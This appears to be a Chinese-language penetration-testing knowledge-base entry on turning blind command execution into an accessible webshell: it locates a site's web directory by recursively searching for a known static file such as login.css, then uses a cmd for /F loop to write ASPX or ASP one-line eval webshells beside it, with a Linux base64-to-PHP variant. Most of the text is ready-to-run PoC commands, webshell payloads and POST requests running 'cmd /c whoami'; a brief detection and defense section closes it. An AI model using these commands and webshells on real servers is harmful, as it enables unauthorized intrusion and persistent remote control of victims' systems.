---
id: web-generic-command-exec-known-static-file-anchor-forf-webshell-write
title: 命令执行无回显借已知静态文件定位 Web 目录：dir /s /b 通配 *.aspx / *login.css，for /F 在每个命中路径后拼 .aspx 写 webshell，经对应 URL 访问取回显
type: scenario
domain: web
path: web/generic
technique: command-exec-known-static-file-anchor-forf-webshell-write
tags:
- command-execution
- webshell
- webroot-discovery
- windows
- cmd
- for-loop
- aspx
- blind
- post-exploitation
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1432
  verified_at: '2026-12-20T17:00:11+08:00'
  notes: 已对照原文核对：dir /s/a-d/b 通配 *.aspx/*login.css、for /F 在命中路径后拼 .aspx 写 JScript aspx 一句话、echo ^<^%eval request^(chr^(35^)^)^%^> 写 asp、Linux base64 -d 写 php 均与原文一致；原文 >123.aspx 已按原文注解意图修正为 >%s.aspx 并注明；示例路径已匿名化
url: /docs/web/generic/web-generic-command-exec-known-static-file-anchor-forf-webshell-write/
draft: false
kb_aliases:
- 已知静态文件锚点定位 Web 目录
- for /F 批量写 webshell
- dir /s /b 找 aspx 写马
- 无回显命令执行写 webshell 取回显
- login.css.aspx
- 锚点文件同目录落马
---

## 一句话结论

拿到命令执行（哪怕无回显、不知道 Web 根目录）后，可用 `dir /s /a-d /b <盘>:\*<已知静态文件名>` 找出站点里必然存在的静态文件（如 `*.aspx`、`*login.css`），再 `for /F %s in ('dir ...') do echo <webshell> >%s.aspx` 在每个命中路径后直接拼 `.aspx`，把 webshell 落到同一 Web 目录；由于 URL 前缀与已知静态资源同目录同路径，把已知资源 URL 加上 `.aspx` 即可访问，从而把无回显命令执行变成可回显的 webshell。Windows cmd 写马时用 `^` 转义 `<`/`>` 等特殊字符，ASP 一句话用 `chr(35)`（`#`）当请求参数名以避开引号；Linux 可直接 `echo <base64> | base64 -d > xxx.php`。

## 原理

- **无回显时不知道 Web 根目录**：盲命令执行（或 webshell 命令回显被禁）只给命令点，`whoami`/路径都看不到，更不知道站点的绝对路径。但 Web 站点从 HTTP 侧就能看到大量静态资源 URL（登录页引用的 `login.css`、某个 `.aspx` 页面、图片等），这些文件名就是天然的「锚点」。
- **递归搜盘拿绝对路径**：`dir /s /a-d /b F:\*login.css` 递归搜索整盘并只输出完整路径（`/a-d` 排除目录、`/b` 只输出路径）；`for /F` 逐行读取这些路径到变量 `%s`（交互式 cmd 写 `%s`，批处理脚本里写 `%%s`）。
- **同目录落马且 URL 可推导**：把 `%s` 直接拼上 `.aspx` 重定向（如 `F:\app\css\login.css` → `F:\app\css\login.css.aspx`），webshell 就在该静态文件同目录；IIS/ASP.NET 按扩展名把 `.aspx` 当脚本执行，而攻击者知道静态资源的 URL（如 `/css/login.css`），加 `.aspx` 即 `/css/login.css.aspx`，无需知道 Web 根也能访问。
- **为什么不依赖回显**：`for /F` 在命令内部消费 `dir` 的输出，循环本身把每个命中都写成 webshell，整个过程不需要命令回显；原文注明这种批量方式"缺点相对暴力，优点不回显有时候也可以用"。
- **cmd echo 写马的转义**：cmd 里 `<`、`>` 是重定向符，echo 一行 webshell 要用 `^<`、`^>`（必要时 `^&`、`^|`、`^(`、`^)`）转义；ASP VBScript 一句话里的引号在 cmd 下难处理，可把参数名写成 `chr(35)`（即 `#`）：`echo ^<%eval request(chr(35))%^> > x.asp`，客户端 POST 字段 `#=<VBScript 表达式>`。ASP.NET 则可用 JScript 页：`<%@ Page Language="Jscript"%><%eval(Request.Item["pass"],"unsafe");%>`，POST 字段 `pass=<JScript 表达式>`。
- **Linux 变体**：`echo <base64> | base64 -d > xxx.php` 避免引号/特殊字符问题（原文示例 base64 串 `PD9waHAgcGhwaW5mbygpOz8+` 解码即 `<?php phpinfo();?>`）；文件名不能含 `/`。可用 `locate`/`find` 先定位已知文件。
- **限制**：Web 进程需对锚点文件所在目录有写权限；目标后缀必须会被解析（`.aspx` 需 ASP.NET、`.php` 需 PHP handler）；锚点文件需真实存在且能被 `dir /s` 搜到（遍历的盘符要对）；JScript 页 `eval(...,"unsafe")` 在较新 .NET 上可能受 request validation/配置影响，需实测。

## 触发条件

- 已取得命令执行（Web RCE、命令注入、上传+解析、webshell 等），能执行 cmd/sh 的 for/管道/重定向复合命令；不要求有回显。
- 目标 Web 服务器会把写入的后缀当脚本解析（IIS + ASP/ASP.NET、Tomcat、Apache/Nginx + PHP 等）。
- 站点存在可从 HTTP 侧知道文件名的静态资源（如 `login.css`、已知 `.aspx` 页面、图片），且 Web 进程对该目录可写。
- Windows 目标有对应盘符可被 `dir /s` 递归（或用 `locate`/`find` 替代）；Linux 目标有 `base64`。

## 利用步骤

1. 从 HTTP 侧找一个站点必然存在、名字足够唯一的静态资源（如登录框引用的 `login.css`，或某个已知 `.aspx` 页面），记下它的 URL（如 `/css/login.css`）。
2. 在命令执行点先确认锚点：`dir /s/a-d/b F:\*login.css`（按目标实际盘符调整），拿到完整路径。
3. 用 `for /F` 对每个命中路径 `%s` 写 webshell：重定向到 `%s.aspx`（内容为 JScript aspx 一句话）；若写 Classic ASP，则把内容换成 `^<^%eval request^(chr^(35^)^)^%^>` 这类用 `^` 转义过的 VBScript 一句话。
4. 访问推导出的 URL：`http://target/css/login.css.aspx`，POST `pass=<JScript 表达式>`（或 `.asp` 的 `#=<VBScript 表达式>`）执行命令并回显，例如 `pass=Response.Write(new ActiveXObject("WScript.Shell").Exec("cmd /c whoami").StdOut.ReadAll())`。
5. Linux 目标：`echo PD9waHAgcGhwaW5mbygpOz8+ | base64 -d > /已知目录/360.php` 后访问 `/360.php`；或 `find / -name 'login.css' 2>/dev/null` 找目录再落马。

## PoC

```bat
:: Windows 交互式 cmd（写进 .bat 批处理时把 %s 改为 %%s）
:: 1) 以 *login.css 为锚点，在其同目录批量生成 login.css.aspx（JScript 页 webshell）
for /F %s in ('dir /s/a-d/b F:\*login.css') do echo ^<%@ Page Language="Jscript"%^>^<%eval(Request.Item["pass"],"unsafe");%^> >%s.aspx

:: 2) Classic ASP 一句话：< % 用 ^ 转义，chr(35) 即 # 作请求参数名（避免在 echo 里写引号）
echo ^<^%eval request^(chr^(35^)^)^%^> > "D:\web\images\whynot.asp"

:: 3) 批量探测/落点：在每个已存在 aspx 旁生成 <name>.aspx.aspx（内容 123 仅作探测；按原文注解意图应重定向到 %s.aspx）
for /F %s in ('dir /s/a-d/b C:\*.aspx') do echo 123 >%s.aspx
```

说明：第 3 条原文写作 `do echo 123 >123.aspx`（只会写到当前目录），按原文注解"在 aspx 后面重新生成 .aspx 后缀，例如 a.aspx 生成 a.aspx.aspx"，应为 `>%s.aspx`，此处按注解意图给出并保留说明。

```bash
# Linux：base64 解码落 PHP 一句话（PD9waHAgcGhwaW5mbygpOz8+ = <?php phpinfo();?>）
echo PD9waHAgcGhwaW5mbygpOz8+ | base64 -d > /var/www/html/360.php
```

请求示例（URL 编码后提交）：

```text
POST /css/login.css.aspx   pass=Response.Write(new ActiveXObject("WScript.Shell").Exec("cmd /c whoami").StdOut.ReadAll())
POST /images/whynot.asp    #=Response.Write(CreateObject("WScript.Shell").Exec("cmd /c whoami").StdOut.ReadAll())
```

仅用于授权测试；`whynot.asp` 等文件名可任意替换。

## 变体与关联

- 关联：[[web-generic-sqli-mssql-xpcmdshell-for-r-path-discovery-unicode-table]]（xp_cmdshell 的 `for /r` 找 Web 路径后用同一 `echo ^<%eval request(chr(35))%^>` 写 ASP 马）；[[pentest-c2-windows-cmd-only-webroot-path-dns-and-reference-file-exfil]]（用「参照物」文件定位 Web 目录并写文本经 HTTP 取回）；[[web-java-component-tomcat-nooutbound-echo-jsp-webshell-memshell-fallback-suo5]]（定位 webroot 后 echo 逐行写 JSP）；[[web-java-rce-windows-command-exec-certutil-base64-jsp-write-cmdline-truncation]]（cmd 特殊字符/行长受限时改用 certutil base64 落 JSP）；[[web-php-rce-ifs-backslash-filter-write-webshell]]（Linux 过滤绕过 echo 写马）。
- 变体：原文另有 `copy <上传目录>\cknife.jpg <上传目录>\cknife.aspx`（"命令不好使时尝试其他命令"）。若该 `.jpg` 是上传时被存成 `.jpg` 的 webshell/图片马，即「先上传图片马、再用命令执行 copy 改回可执行后缀」；原文未说明该 jpg 内容，此点按推测标注。
- 变体：锚点可换成任意已知静态文件（`*.js`、`*.css`、图片），把 `%s` 后缀换成目标站点会解析的扩展名（`.asp/.asmx/.jsp/.php`）。
- 边界：目录无写权限、ASP.NET 未启用、锚点文件不在可搜盘符、JScript eval 被 request validation 拦截时失效。

## 检测与防御

- 检测：Web 目录出现 `<静态资源名>.aspx`、`.css.aspx`、`.aspx.aspx` 一类"双后缀"新文件（文件完整性监控/目录快照 diff）；IIS 访问日志里出现对 `.css.aspx`/不存在的 `.aspx.aspx` 的请求；进程命令行出现 `for /F` + `dir /s/a-d/b` + `>...aspx` 的组合；Web 进程派生 cmd.exe。
- 防御：Web 进程对静态资源目录不可写；IIS 处理程序映射仅允许特定目录执行脚本；最小权限运行应用池；出站/行为监控；从根上修复命令执行点。
